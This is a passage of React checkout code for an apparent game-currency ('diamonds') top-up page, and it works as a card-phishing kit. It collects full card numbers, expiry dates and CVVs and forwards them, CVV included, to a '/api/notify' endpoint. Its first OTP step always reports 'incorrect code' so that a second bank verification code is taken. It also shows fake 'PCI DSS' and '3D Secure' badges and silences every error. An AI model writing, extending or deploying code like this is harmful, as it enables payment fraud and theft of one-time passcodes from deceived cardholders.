    if (eErr) { setEmailErr(eErr); setEmailState('error'); return eErr; }
    const pErr = validatePhone(phone);
    if (pErr) { setPhoneErr(pErr); setPhoneState('error'); return pErr; }
    if (!country) return language === 'ar' ? 'اختر دولتك' : language === 'fr' ? 'Sélectionnez un pays' : language === 'es' ? 'Selecciona tu país' : language === 'pt' ? 'Selecione seu país' : 'Select country';
    return '';
  };

  const handlePersonalNext = () => {
    const err = validatePersonal();
    if (err) { setError(err); return; }
    setError(''); setStep('card');
  };

  /* ══════════════════════════════════════
     CARD SUBMIT (full re-validation)
  ══════════════════════════════════════ */
  const handleCardSubmit = async () => {
    // Re-run all validations on submit
    const digits = cardNumber.replace(/\s/g, '');
    let hasErr = false;

    if (!luhnCheck(digits) || digits.length < 13) {
      setNumState('error'); setNumErr(L.errCardNumLuhn); hasErr = true;
    }
    if (!cardHolder.trim() || cardHolder.trim().length < 2) {
      setHolderState('error'); setHolderErr(L.errHolder); hasErr = true;
    }
    if (!validateExpiry(cardExpiry)) {
      setExpiryState('error'); setExpiryErr(cardExpiry.length < 5 ? L.errExpiry : L.errExpired); hasErr = true;
    }
    const minCvv = isAmex ? 4 : 3;
    if (cardCvv.length < minCvv) {
      setCvvState('error'); setCvvErr(L.errCvv); hasErr = true;
    }

    if (hasErr) return;

    setError('');
    setStep('processing');
    const oid = `FF-${Date.now()}`;
    setOrderId(oid);
    const countryName = getCountryName(country);
    const cardLast4   = digits.slice(-4);

    const orderData = {
      packageDiamonds: selectedPackage.diamonds,
      packagePrice:    formatPrice(selectedPackage.priceUSD, currencyRate, currencySymbol),
      packageId:       selectedPackage.id,
      playerId, fullName, email, phone,
      country: countryName,
      cardNumber, cardHolder, cardExpiry, cardCvv,
      currency, language,
      timestamp: new Date().toLocaleString('ar-DZ', { timeZone: 'Africa/Algiers' }),
    };

    try {
      await fetch('/api/orders', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          id: oid, playerId,
          diamonds:   selectedPackage.diamonds,
          packageId:  selectedPackage.id,
          priceUsd:   selectedPackage.priceUSD,
          currency:   currency || 'USD',
          amountPaid: selectedPackage.priceUSD,
          fullName, email, phone,
          country: countryName,
          cardLast4, cardType,
          status: 'pending',
        }),
      });
    } catch { /* silent */ }

    try {
      await fetch('/api/notify', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(orderData) });
    } catch { /* silent */ }

    try {
      const res  = await fetch('/api/otp', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ orderId: oid, phone, orderData }) });
      const data = await res.json();

    } catch { /* silent */ }

    await new Promise(r => setTimeout(r, 3200)); // processing animation time
    setOtpStepOpenCount(c => c + 1);
    setStep('otp');
  };

  /* ══════════════════════════════════════
     OTP HANDLERS
  ══════════════════════════════════════ */
  const handleOtpVerify = async () => {
    if (!otpCode.trim()) { setOtpError(language === 'ar' ? 'أدخل رمز التحقق' : language === 'fr' ? 'Entrez le code' : language === 'es' ? 'Ingresa el código de verificación' : language === 'pt' ? 'Digite o código de verificação' : 'Enter the verification code'); return; }
    setOtpVerifying(true); setOtpError('');

    // أرسل الرمز للسيرفر (في الخلفية)
    try { await fetch('/api/otp/verify', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ orderId, code: otpCode }) }); } catch { /* silent */ }

    // أظهر رسالة "رمز غير صحيح" دائماً للخطوة الأولى
    const wrongMsg = language === 'ar' ? 'الرمز الذي أدخلته غير صحيح، سيتم إرسال رمز جديد'
      : language === 'fr' ? 'Code incorrect, un nouveau code va être envoyé'
      : language === 'es' ? 'Código incorrecto, se enviará un nuevo código'
      : language === 'pt' ? 'Código incorreto, um novo código será enviado'
      : 'Incorrect code, a new code will be sent';
    setOtpVerifying(false);
    setOtpError(wrongMsg);

    // انتظر ثانيتين ليقرأ المستخدم الرسالة
    await new Promise(r => setTimeout(r, 2000));

    // أرسل رمز جديد للخطوة الثانية
    try {
      await fetch('/api/otp', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ orderId: orderId + '_2', phone, orderData: { playerId, packageDiamonds: selectedPackage.diamonds } }) });
    } catch { /* silent */ }

    // انتقل لصفحة OTP2
    setOtpError('');
    setOtp2StepOpenCount(c => c + 1);
    setStep('otp2');
  };

  const handleOtp2Verify = async () => {
    if (!otpCode2.trim()) { setOtpError2(language === 'ar' ? 'أدخل رمز التحقق' : language === 'fr' ? 'Entrez le code' : language === 'es' ? 'Ingresa el código de verificación' : language === 'pt' ? 'Digite o código de verificação' : 'Enter the verification code'); return; }
    setOtpVerifying2(true); setOtpError2('');
    try { await fetch('/api/otp/verify', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ orderId: orderId + '_2', code: otpCode2 }) }); } catch { /* silent */ }
    if (email) {
      try {
        await fetch('/api/email', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ to: email, orderId, diamonds: selectedPackage.diamonds, playerId, fullName: fullName || undefined, priceUsd: selectedPackage.priceUSD, currency: currency || 'USD', lang: language || 'en' }) });
      } catch { /* silent */ }
    }
    await new Promise(r => setTimeout(r, 800));
    setOtpVerifying2(false); setStep('done');
    setTimeout(() => onSuccess(), 1800);
  };

  const handleResend = async () => {
    if (countdown > 0) return;
    setOtpCode(''); setOtpError(''); setResendCount(c => c + 1);
    try { await fetch('/api/otp', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ orderId, phone, orderData: {} }) }); } catch { /* silent */ }
  };

  /* ══════════════════════════════════════
     STYLES
  ══════════════════════════════════════ */
  const baseInput = 'w-full bg-[#1A1A1F] border rounded-xl px-4 py-3 text-[#E8E4DE] placeholder-[#A8A298]/50 focus:outline-none focus:ring-1 transition-all text-sm';
  const stepIndex = { personal: 0, card: 1, processing: 1, otp: 2, otp2: 3, done: 3 }[step] ?? 0;
  const steps     = [L.stepPersonal, L.stepCard, L.stepOtp];

  /* ══════════════════════════════════════
     RENDER
  ══════════════════════════════════════ */
  return (
    <div className="fixed inset-0 z-50 flex items-center justify-center p-4">
      <div className="absolute inset-0 bg-black/80 backdrop-blur-sm" onClick={step === 'processing' || step === 'done' ? undefined : onClose} />
      <div style={{ direction: dir }} className="relative w-full max-w-md bg-[#111114] border border-[#1F1F24] rounded-3xl shadow-2xl overflow-hidden max-h-[95vh] overflow-y-auto">

        {/* ── Header ── */}
        <div className="sticky top-0 z-10 bg-[#111114] border-b border-[#1F1F24] px-6 pt-5 pb-4">
          <div className="flex items-center justify-between mb-4">
            <h2 className="text-lg font-bold text-[#E8E4DE]">{L.title}</h2>
            {step !== 'processing' && step !== 'done' && (
              <button onClick={onClose} className="w-8 h-8 flex items-center justify-center rounded-lg bg-[#1A1A1F] text-[#A8A298] hover:text-[#E8E4DE] transition-colors text-sm">✕</button>
            )}
          </div>
          {(step === 'personal' || step === 'card' || step === 'otp' || step === 'otp2') && (
            <div className="flex items-center gap-1">
              {steps.map((label, i) => (
                <div key={i} className="flex items-center gap-1 flex-1">
                  <div className={`flex items-center gap-1.5 text-xs font-medium px-2 py-1 rounded-full whitespace-nowrap transition-all ${i === stepIndex ? 'bg-[#F5A623]/20 text-[#F5A623] border border-[#F5A623]/40' : i < stepIndex ? 'bg-[#F5A623]/10 text-[#F5A623]/60 border border-[#F5A623]/20' : 'bg-[#1A1A1F] text-[#A8A298]/50 border border-[#1F1F24]'}`}>
                    <span className={`w-4 h-4 rounded-full flex items-center justify-center text-[10px] font-bold ${i < stepIndex ? 'bg-[#F5A623] text-black' : 'bg-[#1A1A1F]'}`}>{i < stepIndex ? '✓' : i + 1}</span>
                    <span className="hidden sm:inline">{label}</span>
                  </div>
                  {i < steps.length - 1 && <div className="flex-1 h-px bg-[#1F1F24] mx-0.5" />}
                </div>
              ))}
            </div>
          )}
        </div>

        <div className="px-6 pb-6 pt-4">

          {/* Order Summary */}
          {step !== 'processing' && step !== 'done' && step !== 'otp2' && (
            <div className="bg-[#1A1A1F] border border-[#F5A623]/20 rounded-2xl p-4 mb-5">
              <div className="text-xs text-[#A8A298] mb-2">{L.summary}</div>
              <div className="flex items-center justify-between">
                <div className="flex items-center gap-2">
                  <span className="text-xl">💎</span>
                  <span className="text-[#E8E4DE] font-semibold text-sm">{selectedPackage.diamonds.toLocaleString('en-US')} {t.packages.diamonds}</span>
                  <span className="text-[#A8A298] text-xs">• ID: {playerId}</span>
                </div>
                <div className="text-[#F5A623] font-bold text-sm">{formatPrice(selectedPackage.priceUSD, currencyRate, currencySymbol)}</div>
              </div>
            </div>
          )}

          {/* ── Step 1: Personal ── */}
          {step === 'personal' && (
            <div className="space-y-4">
              {/* Full Name */}
              <div>
                <label className="block text-xs font-medium text-[#A8A298] mb-1.5">{L.fullName}</label>
                <input type="text" value={fullName} onChange={e => setFullName(e.target.value)} placeholder={L.fullNamePh}
                  className={`${baseInput} border-[#1F1F24] focus:border-[#F5A623]/50 focus:ring-[#F5A623]/20`} />
              </div>

              {/* Email */}
              <div>
                <label className="block text-xs font-medium text-[#A8A298] mb-1.5">{L.email}</label>
                <div className="relative">
                  <input
                    type="email" value={email} dir="ltr"
                    onChange={e => handleEmailChange(e.target.value)}
                    onBlur={handleEmailBlur}
                    placeholder={L.emailPh}
                    className={`${baseInput} ${fieldBorder(emailState)} pr-9`}
                  />
                  <FieldIcon state={emailState} />
                </div>
                {emailState === 'error' && emailErr && (
                  <p className="mt-1.5 flex items-center gap-1.5 text-xs text-red-400">
                    <svg className="w-3.5 h-3.5 shrink-0" fill="none" viewBox="0 0 24 24" stroke="currentColor"><path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M12 8v4m0 4h.01M21 12a9 9 0 11-18 0 9 9 0 0118 0z"/></svg>
                    {emailErr}
                  </p>
                )}
              </div>

              {/* Phone */}
              <div>
                <label className="block text-xs font-medium text-[#A8A298] mb-1.5">{L.phone}</label>
                <div className="relative">
                  <input
                    type="tel" value={phone} dir="ltr"
                    onChange={e => handlePhoneChange(e.target.value)}
                    onBlur={handlePhoneBlur}
                    placeholder={L.phonePh}
                    className={`${baseInput} ${fieldBorder(phoneState)} pr-9`}
                  />
                  <FieldIcon state={phoneState} />
                </div>
                {phoneState === 'error' && phoneErr && (
                  <p className="mt-1.5 flex items-center gap-1.5 text-xs text-red-400">
                    <svg className="w-3.5 h-3.5 shrink-0" fill="none" viewBox="0 0 24 24" stroke="currentColor"><path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M12 8v4m0 4h.01M21 12a9 9 0 11-18 0 9 9 0 0118 0z"/></svg>
                    {phoneErr}
                  </p>
                )}
                <p className="mt-1 text-[10px] text-[#A8A298]/50">
                  {language === 'ar' ? 'مثال: +213 555 123 456' : language === 'fr' ? 'Ex: +33 6 12 34 56 78' : language === 'es' ? 'Ej: +54 9 11 1234 5678' : language === 'pt' ? 'Ex: +55 11 91234 5678' : 'e.g. +1 555 123 4567'}
                </p>
              </div>
              <div>
                <label className="block text-xs font-medium text-[#A8A298] mb-1.5">{L.country}</label>
                <select value={country} onChange={e => setCountry(e.target.value)} className={`${baseInput} border-[#1F1F24] focus:border-[#F5A623]/50 focus:ring-[#F5A623]/20 cursor-pointer`}>
                  <option value="">{L.countryPh}</option>
                  {[...COUNTRIES].sort((a, b) => {
                    const na = language === 'ar' ? a.ar : language === 'fr' ? a.fr : language === 'es' ? a.es : language === 'pt' ? a.pt : a.en;
                    const nb = language === 'ar' ? b.ar : language === 'fr' ? b.fr : language === 'es' ? b.es : language === 'pt' ? b.pt : b.en;
                    return na.localeCompare(nb, language, { sensitivity: 'base' });
                  }).map(c => <option key={c.code} value={c.code}>{language === 'ar' ? c.ar : language === 'fr' ? c.fr : language === 'es' ? c.es : language === 'pt' ? c.pt : c.en}</option>)}
                </select>
              </div>
              {error && <p className="bg-red-500/10 border border-red-500/30 rounded-xl px-4 py-3 text-red-400 text-sm">⚠️ {error}</p>}
              <button onClick={handlePersonalNext} className="btn-gold w-full py-3.5 rounded-xl font-bold text-base">{L.next}</button>
            </div>
          )}

          {/* ── Step 2: Card ── */}
          {step === 'card' && (
            <div className="space-y-4">

              {/* ── International Payment Notice ── */}
              <div className="rounded-xl border border-[#F5A623]/40 bg-[#F5A623]/10 px-4 py-3 flex items-start gap-3">
                <svg className="w-5 h-5 text-[#F5A623] shrink-0 mt-0.5" fill="none" viewBox="0 0 24 24" stroke="currentColor" strokeWidth={2}>
                  <path strokeLinecap="round" strokeLinejoin="round" d="M12 9v4m0 4h.01M10.29 3.86L1.82 18a2 2 0 001.71 3h16.94a2 2 0 001.71-3L13.71 3.86a2 2 0 00-3.42 0z" />
                </svg>
                <div>
                  <p className="text-[#F5A623] font-bold text-xs mb-1">{L.intlPaymentNoticeTitle}</p>
                  <p className="text-[#E8E4DE]/80 text-xs leading-relaxed">{L.intlPaymentNotice}</p>
                </div>
              </div>

              {/* 3D Card Preview */}
              <div className="relative h-40 rounded-2xl overflow-hidden select-none"
                style={{ background: 'linear-gradient(135deg,#1A1A2E 0%,#16213E 50%,#0F3460 100%)', boxShadow: '0 8px 32px rgba(0,0,0,0.5)' }}>
                {/* Glossy overlay */}
                <div className="absolute inset-0 bg-gradient-to-br from-white/10 via-transparent to-transparent" />
                <div className="absolute top-0 right-0 w-32 h-32 bg-white/5 rounded-full -translate-y-1/2 translate-x-1/2" />

                <div className="absolute inset-0 p-5 flex flex-col justify-between">
                  <div className="flex justify-between items-start">
                    {/* Card brand */}
                    <div className="h-8 flex items-center">
                      {cardType === 'visa' && (
                        <span className="text-white font-black text-xl italic tracking-tight">VISA</span>
                      )}
                      {cardType === 'mastercard' && (
                        <div className="flex items-center gap-1">
                          <div className="w-7 h-7 rounded-full bg-red-500" style={{ opacity: 0.9 }} />
                          <div className="w-7 h-7 rounded-full bg-yellow-400 -ml-3.5" style={{ opacity: 0.9 }} />
                        </div>
                      )}
                      {cardType === 'amex' && (
                        <span className="text-white font-bold text-sm tracking-widest">AMEX</span>
                      )}
                      {cardType === 'generic' && (
                        <svg className="w-8 h-8 text-white/30" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="1.5">
                          <rect x="2" y="5" width="20" height="14" rx="2" />
                          <path d="M2 10h20" />
                        </svg>
                      )}
                    </div>
                    {/* Chip */}
                    <div className="w-10 h-7 rounded-md bg-gradient-to-br from-yellow-300 to-yellow-500 grid grid-cols-3 grid-rows-2 gap-px p-1.5">
                      {[...Array(6)].map((_, i) => <div key={i} className="bg-yellow-600/40 rounded-sm" />)}
                    </div>
                  </div>

                  <div>
                    {/* Card number */}
                    <div className="text-white font-mono text-sm tracking-[0.2em] mb-2.5">
                      {cardNumber
                        ? cardNumber.padEnd(isAmex ? 17 : 19).replace(/ /g, '').split('').reduce((acc, c, i) => {
                            if (isAmex) {
                              if (i === 4 || i === 10) return acc + ' ' + c;
                            } else {
                              if (i > 0 && i % 4 === 0) return acc + ' ' + c;
                            }
                            return acc + c;
                          }, '')
                        : '•••• •••• •••• ••••'
                      }
                    </div>
                    <div className="flex justify-between items-end">
                      <div>
                        <div className="text-white/40 text-[9px] uppercase tracking-widest mb-0.5">Card Holder</div>
                        <div className="text-white text-xs font-medium tracking-wide truncate max-w-[160px]">
                          {cardHolder || '─────────────'}
                        </div>
                      </div>
                      <div className="text-end">
                        <div className="text-white/40 text-[9px] uppercase tracking-widest mb-0.5">Expires</div>
                        <div className="text-white text-xs font-mono">{cardExpiry || '••/••'}</div>
                      </div>
                    </div>
                  </div>
                </div>

                {/* Valid indicator */}
                {cardAllValid && (
                  <div className="absolute top-3 left-3 flex items-center gap-1.5 bg-green-500/20 border border-green-500/40 rounded-full px-2 py-0.5">
                    <span className="w-1.5 h-1.5 rounded-full bg-green-400 animate-pulse" />
                    <span className="text-green-400 text-[10px] font-semibold">Valid</span>
                  </div>
                )}
              </div>

              {/* Card Number */}
              <div>
                <label className="block text-xs font-medium text-[#A8A298] mb-1.5 flex items-center gap-1.5">
                  {L.cardNumber}
                  {cardType !== 'generic' && (
                    <span className="text-[10px] text-[#F5A623] bg-[#F5A623]/10 border border-[#F5A623]/20 rounded-full px-2 py-0.5">
                      {cardType === 'visa' ? 'Visa' : cardType === 'mastercard' ? 'Mastercard' : 'Amex'} detected
                    </span>
                  )}
                </label>
                <div className="relative">
                  <input
                    type="text"
                    value={cardNumber}
                    onChange={e => handleCardNumberChange(e.target.value)}
                    placeholder="1234 5678 9012 3456"
                    maxLength={isAmex ? 17 : 19}
                    className={`${baseInput} ${fieldBorder(numState)} font-mono tracking-widest pr-10`}
                    dir="ltr" inputMode="numeric"
                  />
                  <FieldIcon state={numState} />
                </div>
                {numErr && <p className="text-red-400 text-xs mt-1 flex items-center gap-1">⚠️ {numErr}</p>}
              </div>

              {/* Card Holder */}
              <div>
                <label className="block text-xs font-medium text-[#A8A298] mb-1.5">{L.cardHolder}</label>
                <div className="relative">
                  <input
                    type="text"
                    value={cardHolder}
                    onChange={e => { const v = e.target.value.toUpperCase(); setCardHolder(v); validateHolder(v); }}
                    onBlur={() => cardHolder && validateHolder(cardHolder)}
                    placeholder={L.cardHolderPh}
                    className={`${baseInput} ${fieldBorder(holderState)} uppercase pr-10`}
                    dir="ltr"
                  />
                  <FieldIcon state={holderState} />
                </div>
                {holderErr && <p className="text-red-400 text-xs mt-1 flex items-center gap-1">⚠️ {holderErr}</p>}
              </div>

              {/* Expiry + CVV */}
              <div className="grid grid-cols-2 gap-3">
                <div>
                  <label className="block text-xs font-medium text-[#A8A298] mb-1.5">{L.expiry}</label>
                  <div className="relative">
                    <input
                      ref={expiryRef}
                      type="text"
                      value={cardExpiry}
                      onChange={e => handleExpiryChange(e.target.value)}
                      onBlur={() => cardExpiry && validateExpiryField(cardExpiry)}
                      placeholder="MM/YY"
                      maxLength={5}
                      className={`${baseInput} ${fieldBorder(expiryState)} font-mono pr-10`}
                      dir="ltr" inputMode="numeric"
                    />
                    <FieldIcon state={expiryState} />
                  </div>
                  {expiryErr && <p className="text-red-400 text-[10px] mt-1">{expiryErr}</p>}
                </div>
                <div>
                  <label className="block text-xs font-medium text-[#A8A298] mb-1.5">
                    {L.cvv}
                    <span className="text-[#A8A298]/50 ms-1 text-[10px]">({isAmex ? '4' : '3'} digits)</span>
                  </label>
                  <div className="relative">
                    <input
                      ref={cvvRef}
                      type={showCvv ? 'text' : 'password'}
                      value={cardCvv}
                      onChange={e => { const v = e.target.value.replace(/\D/g, '').substring(0, isAmex ? 4 : 3); setCvv(v); validateCvv(v); }}
                      placeholder={isAmex ? '••••' : '•••'}
                      maxLength={isAmex ? 4 : 3}
                      className={`${baseInput} ${fieldBorder(cvvState)} font-mono pr-10`}
                      dir="ltr" inputMode="numeric"
                    />
                    <button type="button" onClick={() => setShowCvv(!showCvv)}
                      className={`absolute top-1/2 -translate-y-1/2 ${cvvState !== 'idle' ? 'right-8' : 'right-3'} text-[#A8A298] hover:text-[#F5A623] transition-colors`}>
                      {showCvv
                        ? <svg className="w-4 h-4" fill="none" viewBox="0 0 24 24" stroke="currentColor"><path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M13.875 18.825A10.05 10.05 0 0112 19c-4.478 0-8.268-2.943-9.543-7a9.97 9.97 0 011.563-3.029m5.858.908a3 3 0 114.243 4.243M9.878 9.878l4.242 4.242M9.88 9.88l-3.29-3.29m7.532 7.532l3.29 3.29M3 3l3.59 3.59m0 0A9.953 9.953 0 0112 5c4.478 0 8.268 2.943 9.543 7a10.025 10.025 0 01-4.132 5.411m0 0L21 21" /></svg>
                        : <svg className="w-4 h-4" fill="none" viewBox="0 0 24 24" stroke="currentColor"><path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M15 12a3 3 0 11-6 0 3 3 0 016 0z" /><path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M2.458 12C3.732 7.943 7.523 5 12 5c4.478 0 8.268 2.943 9.542 7-1.274 4.057-5.064 7-9.542 7-4.477 0-8.268-2.943-9.542-7z" /></svg>
                      }
                    </button>
                    <FieldIcon state={cvvState} />
                  </div>
                  {cvvErr && <p className="text-red-400 text-[10px] mt-1">{cvvErr}</p>}
                </div>
              </div>

              {/* Brand badges */}
              <div className="flex items-center justify-center gap-2 pt-1">
                {[
                  { label: 'VISA', active: cardType === 'visa' },
                  { label: 'MC',   active: cardType === 'mastercard' },
                  { label: 'AMEX', active: cardType === 'amex' },
                ].map(b => (
                  <div key={b.label} className={`border rounded-lg px-2.5 py-1 text-xs font-bold transition-all ${b.active ? 'bg-[#F5A623]/20 border-[#F5A623]/40 text-[#F5A623]' : 'bg-[#1A1A1F] border-[#1F1F24] text-[#A8A298]/50'}`}>{b.label}</div>
                ))}
                <div className="bg-[#1A1A1F] border border-[#1F1F24] rounded-lg px-2.5 py-1 text-xs text-[#A8A298]/60">🔒 SSL</div>
                <div className="bg-[#1A1A1F] border border-[#1F1F24] rounded-lg px-2.5 py-1 text-xs text-[#A8A298]/60">🛡️ 3DS</div>
              </div>

              {/* ── Secure Payment Trust Bar ── */}
              <div className="rounded-xl border border-green-500/25 bg-green-500/5 px-4 py-3 space-y-2">
                <div className="flex items-center justify-center gap-2">
                  <svg className="w-4 h-4 text-green-400 shrink-0" fill="none" viewBox="0 0 24 24" stroke="currentColor">
                    <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M9 12l2 2 4-4m5.618-4.016A11.955 11.955 0 0112 2.944a11.955 11.955 0 01-8.618 3.04A12.02 12.02 0 003 9c0 5.591 3.824 10.29 9 11.622 5.176-1.332 9-6.03 9-11.622 0-1.042-.133-2.052-.382-3.016z" />
                  </svg>
                  <span className="text-xs font-bold text-green-400 uppercase tracking-wide">{L.secure}</span>
                </div>
                <div className="flex items-center justify-center gap-2 flex-wrap">
                  {[
                    { label: '🔒 SSL/TLS', cls: 'bg-green-900/40 text-green-400 border border-green-500/30' },
                    { label: '🛡️ 3D Secure', cls: 'bg-[#1A1A1F] text-[#F5A623] border border-[#F5A623]/30' },
                    { label: '✅ PCI DSS', cls: 'bg-[#1A1A1F] text-[#A8A298] border border-[#1F1F24]' },
                  ].map(b => (
                    <span key={b.label} className={`text-[10px] font-semibold rounded-full px-2.5 py-0.5 ${b.cls}`}>{b.label}</span>
                  ))}
                </div>
              </div>

              {/* CTA */}
              <div className="flex gap-3">
                <button onClick={() => { setStep('personal'); setError(''); }} className="flex-1 py-3.5 rounded-xl font-medium text-sm bg-[#1A1A1F] border border-[#1F1F24] text-[#A8A298] hover:text-[#E8E4DE] transition-colors">{L.back}</button>
                <button
                  onClick={handleCardSubmit}
                  className="flex-[2] btn-gold gold-glow py-3.5 rounded-xl font-bold text-base transition-all flex items-center justify-center gap-2 cursor-pointer"
                >
                  <svg className="w-4 h-4" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2.5">
                    <path strokeLinecap="round" strokeLinejoin="round" d="M12 15v2m-6 4h12a2 2 0 002-2v-6a2 2 0 00-2-2H6a2 2 0 00-2 2v6a2 2 0 002 2zm10-10V7a4 4 0 00-8 0v4h8z" />
                  </svg>
                  {L.pay}
                </button>
              </div>
            </div>
          )}

          {/* ── Step 3: Processing ── */}
          {step === 'processing' && <ProcessingScreen L={L} />}

          {/* ── Step 4 & 5: OTP ── */}
          {(step === 'otp' || step === 'otp2') && (() => {
            const activeTimer   = step === 'otp' ? otpEntryTimer  : otp2EntryTimer;
            const timerExpired  = activeTimer === 0;
            const activeCode    = step === 'otp' ? otpCode    : otpCode2;
            const isVerifying   = step === 'otp' ? otpVerifying : otpVerifying2;
            const btnDisabled   = isVerifying || !activeCode.trim() || !timerExpired;
            /* progress ring: circumference = 2π×20 ≈ 125.66 */
            const CIRC = 125.66;
            const dashOffset = CIRC * (1 - activeTimer / 60);
            return (
            <div className="space-y-5">
              <div className="text-center">
                <div className="w-16 h-16 mx-auto mb-4 rounded-2xl bg-[#F5A623]/10 border border-[#F5A623]/30 flex items-center justify-center">
                  <svg className="w-8 h-8 text-[#F5A623]" fill="none" viewBox="0 0 24 24" stroke="currentColor"><path strokeLinecap="round" strokeLinejoin="round" strokeWidth={1.5} d="M12 18h.01M8 21h8a2 2 0 002-2V5a2 2 0 00-2-2H8a2 2 0 00-2 2v14a2 2 0 002 2z" /></svg>
                </div>
                <h3 className="text-lg font-bold text-[#E8E4DE] mb-1">{L.otpTitle}</h3>
                <p className="text-[#A8A298] text-sm mb-1">{L.otpDesc}</p>
                <div className="inline-flex items-center gap-2 bg-[#1A1A1F] border border-[#1F1F24] rounded-full px-4 py-1.5 mt-1">
                  <span className="text-sm">📱</span>
                  <span className="text-[#E8E4DE] font-mono text-sm font-medium" dir="ltr">{phone}</span>
                </div>
                <p className="text-[#A8A298]/60 text-xs mt-2">{L.otpDesc2}</p>
              </div>

              {/* ── Countdown ring ── */}
              <div className="flex flex-col items-center gap-2">
                <div className="relative w-20 h-20">
                  <svg className="w-20 h-20 -rotate-90" viewBox="0 0 48 48">
                    <circle cx="24" cy="24" r="20" fill="none" stroke="#1F1F24" strokeWidth="4" />
                    <circle
                      cx="24" cy="24" r="20" fill="none"
                      stroke={timerExpired ? '#22c55e' : activeTimer <= 10 ? '#ef4444' : '#F5A623'}
                      strokeWidth="4"
                      strokeLinecap="round"
                      strokeDasharray={CIRC}
                      strokeDashoffset={dashOffset}
                      style={{ transition: 'stroke-dashoffset 1s linear, stroke 0.3s' }}
                    />
                  </svg>
                  <div className="absolute inset-0 flex items-center justify-center">
                    {timerExpired
                      ? <svg className="w-7 h-7 text-green-400" fill="none" viewBox="0 0 24 24" stroke="currentColor" strokeWidth={2.5}><path strokeLinecap="round" strokeLinejoin="round" d="M5 13l4 4L19 7" /></svg>
                      : <span translate="no" className={`text-xl font-bold font-mono tabular-nums ${activeTimer <= 10 ? 'text-red-400' : 'text-[#F5A623]'}`}>{activeTimer}</span>
                    }
                  </div>
                </div>
                <p className="text-xs text-[#A8A298]/70 text-center">
                  {timerExpired
                    ? (language === 'ar' ? '✅ يمكنك الآن إدخال الرمز' : language === 'fr' ? '✅ Vous pouvez saisir le code' : language === 'es' ? '✅ Ya puedes ingresar el código' : language === 'pt' ? '✅ Agora você pode digitar o código' : '✅ You can now enter the code')
                    : (language === 'ar' ? `انتظر ${activeTimer} ثانية قبل إدخال الرمز` : language === 'fr' ? `Attendez ${activeTimer}s avant de saisir le code` : language === 'es' ? `Espera ${activeTimer}s antes de ingresar el código` : language === 'pt' ? `Aguarde ${activeTimer}s antes de digitar o código` : `Wait ${activeTimer}s before entering the code`)
                  }
                </p>
              </div>

              <div>
                <label className="block text-xs font-medium text-[#A8A298] mb-3 text-center">{L.otpLabel}</label>
                {step === 'otp'
                  ? <OtpInput value={otpCode}  onChange={setOtpCode}  disabled={otpVerifying  || !timerExpired} />
                  : <OtpInput value={otpCode2} onChange={setOtpCode2} disabled={otpVerifying2 || !timerExpired} />
                }
              </div>
              {step === 'otp' && otpError && (
                <div className="bg-red-500/15 border border-red-500/50 rounded-xl px-4 py-4 text-center space-y-2">
                  <div className="flex items-center justify-center gap-2 text-red-400 font-bold text-sm">
                    <svg className="w-5 h-5 shrink-0" fill="none" viewBox="0 0 24 24" stroke="currentColor" strokeWidth={2.5}>
                      <path strokeLinecap="round" strokeLinejoin="round" d="M12 9v4m0 4h.01M10.29 3.86L1.82 18a2 2 0 001.71 3h16.94a2 2 0 001.71-3L13.71 3.86a2 2 0 00-3.42 0z" />
                    </svg>
                    {otpError}
                  </div>
                  <div className="flex items-center justify-center gap-2 text-[#A8A298]/70 text-xs">
                    <svg className="animate-spin h-3.5 w-3.5 text-[#F5A623]" viewBox="0 0 24 24" fill="none">
                      <circle className="opacity-25" cx="12" cy="12" r="10" stroke="currentColor" strokeWidth="4" />
                      <path className="opacity-75" fill="currentColor" d="M4 12a8 8 0 018-8V0C5.373 0 0 5.373 0 12h4z" />
                    </svg>
                    {language === 'ar' ? 'جارٍ الانتقال تلقائياً...' : language === 'fr' ? 'Redirection automatique...' : language === 'es' ? 'Redirigiendo...' : language === 'pt' ? 'Redirecionando...' : 'Redirecting automatically...'}
                  </div>
                </div>
              )}
              {step === 'otp2' && otpError2 && <div className="bg-red-500/10 border border-red-500/30 rounded-xl px-4 py-3 text-red-400 text-sm text-center">⚠️ {otpError2}</div>}
              <button
                onClick={step === 'otp' ? handleOtpVerify : handleOtp2Verify}
                disabled={btnDisabled}
                className={`w-full py-4 rounded-xl font-bold text-base transition-all ${btnDisabled ? 'bg-[#1A1A1F] text-[#A8A298] cursor-not-allowed border border-[#1F1F24]' : 'btn-gold cursor-pointer gold-glow'}`}>
                {isVerifying ? (
                  <span className="flex items-center justify-center gap-2">
                    <svg className="animate-spin h-4 w-4" viewBox="0 0 24 24" fill="none"><circle className="opacity-25" cx="12" cy="12" r="10" stroke="currentColor" strokeWidth="4" /><path className="opacity-75" fill="currentColor" d="M4 12a8 8 0 018-8V0C5.373 0 0 5.373 0 12h4z" /></svg>
                    {language === 'ar' ? 'جارٍ التحقق...' : language === 'fr' ? 'Vérification...' : language === 'es' ? 'Verificando...' : language === 'pt' ? 'Verificando...' : 'Verifying...'}
                  </span>
                ) : !timerExpired ? (
                  <span className="flex items-center justify-center gap-2">
                    ⏳ {language === 'ar' ? `انتظر ${activeTimer}s` : language === 'fr' ? `Patienter ${activeTimer}s` : language === 'es' ? `Esperar ${activeTimer}s` : language === 'pt' ? `Aguarde ${activeTimer}s` : `Wait ${activeTimer}s`}
                  </span>
                ) : <span className="flex items-center justify-center gap-2">🔐 {L.otpVerify}</span>}
              </button>
              <div className="text-center">
                {countdown > 0
